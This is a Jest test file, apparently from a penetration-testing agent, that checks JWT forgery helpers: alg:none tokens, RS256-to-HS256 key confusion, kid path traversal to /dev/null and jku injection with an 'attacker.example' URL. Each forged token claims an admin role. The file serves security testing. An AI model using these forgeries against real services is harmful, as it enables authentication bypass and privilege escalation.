import crypto from 'crypto';
import jwt from 'jsonwebtoken';
import {
  forge_alg_none,
  jwk_to_pem,
  resign_rs_to_hs,
  forge_kid_path_traversal,
  forge_jku_injection,
} from '../../apps/agents/vuln-auth/jwt-forge';

describe('jwt-forge: alg:none', () => {
  it('서명이 제거된 3-세그먼트 토큰을 생성한다', () => {
    const token = forge_alg_none({ sub: 'user', role: 'user' });
    const parts = token.split('.');
    expect(parts).toHaveLength(3);
    expect(parts[2]).toBe(''); // 서명 없음
    const header = JSON.parse(Buffer.from(parts[0], 'base64').toString());
    expect(header.alg).toBe('none');
    const payload = JSON.parse(Buffer.from(parts[1], 'base64').toString());
    expect(payload.role).toBe('user');
    expect(payload.exp).toBeGreaterThan(Math.floor(Date.now() / 1000)); // 미래 만료
  });
});

describe('jwt-forge: RS256 → HS256 key confusion', () => {
  // 실제 RSA 키쌍으로 공개키를 HMAC 시크릿으로 재사용하는 취약 서버를 모사한다.
  const { publicKey, privateKey } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
  const public_pem = publicKey.export({ type: 'spki', format: 'pem' }).toString();
  const public_jwk = publicKey.export({ format: 'jwk' }) as crypto.JsonWebKey;

  it('JWK(RSA n/e)를 SPKI PEM으로 변환하며 원본 공개키와 일치한다', () => {
    const pem = jwk_to_pem({ ...public_jwk });
    expect(pem).not.toBeNull();
    // 변환 PEM으로 다시 KeyObject를 만들어 원본과 동일한 공개키인지 확인
    const rebuilt = crypto.createPublicKey(pem as string);
    expect(rebuilt.export({ type: 'spki', format: 'pem' }).toString()).toBe(public_pem);
  });

  it('공개키 PEM으로 HS256 재서명한 토큰의 서명이 "공개키=HMAC시크릿"으로 검증된다', () => {
    // jsonwebtoken 9+는 HMAC+PEM 검증을 거부하므로(key-confusion 완화), 취약 서버가
    // 실제로 수행하는 raw HMAC 검증을 직접 재현해 서명 일치를 확인한다.
    const pem = jwk_to_pem({ ...public_jwk }) as string;
    const forged = resign_rs_to_hs({ sub: 'attacker', role: 'admin' }, pem) as string;
    expect(forged).not.toBeNull();
    const [h, p, sig] = forged.split('.');
    const header = JSON.parse(Buffer.from(h, 'base64').toString());
    expect(header.alg).toBe('HS256'); // alg 혼동: 토큰은 HS256 주장
    const expected = crypto.createHmac('sha256', pem).update(`${h}.${p}`).digest('base64url');
    expect(sig).toBe(expected); // 공개키를 HMAC 시크릿으로 쓴 서버는 이 서명을 유효로 판정
    const payload = JSON.parse(Buffer.from(p, 'base64').toString());
    expect(payload.role).toBe('admin');
  });

  it('정상 서버(RS256 개인키 검증)는 위조 HS256 토큰을 거부한다 (음성 케이스)', () => {
    const forged = resign_rs_to_hs({ role: 'admin' }, public_pem) as string;
    expect(() => jwt.verify(forged, publicKey, { algorithms: ['RS256'] })).toThrow();
    void privateKey;
  });
});

describe('jwt-forge: kid path traversal', () => {
  it('kid를 /dev/null로 지정하고 빈 키 HMAC으로 서명한다', () => {
    const token = forge_kid_path_traversal({ sub: 'x', role: 'admin' }) as string;
    const [h, p, sig] = token.split('.');
    const header = JSON.parse(Buffer.from(h, 'base64').toString());
    expect(header.kid).toContain('/dev/null');
    expect(header.alg).toBe('HS256');
    // /dev/null 내용은 빈 문자열 → 빈 키 HMAC-SHA256 재계산 시 서명이 일치해야 함
    const expected = crypto.createHmac('sha256', '').update(`${h}.${p}`).digest('base64url');
    expect(sig).toBe(expected);
    const payload = JSON.parse(Buffer.from(p, 'base64').toString());
    expect(payload.role).toBe('admin');
  });
});

describe('jwt-forge: jku 주입', () => {
  it('jku 헤더에 공격자 URL을 삽입한 토큰을 생성한다', () => {
    const token = forge_jku_injection({ sub: 'x' }, 'http://attacker.example/jwks.json') as string;
    const header = JSON.parse(Buffer.from(token.split('.')[0], 'base64').toString());
    expect(header.jku).toBe('http://attacker.example/jwks.json');
    expect(header.alg).toBe('RS256');
  });
});
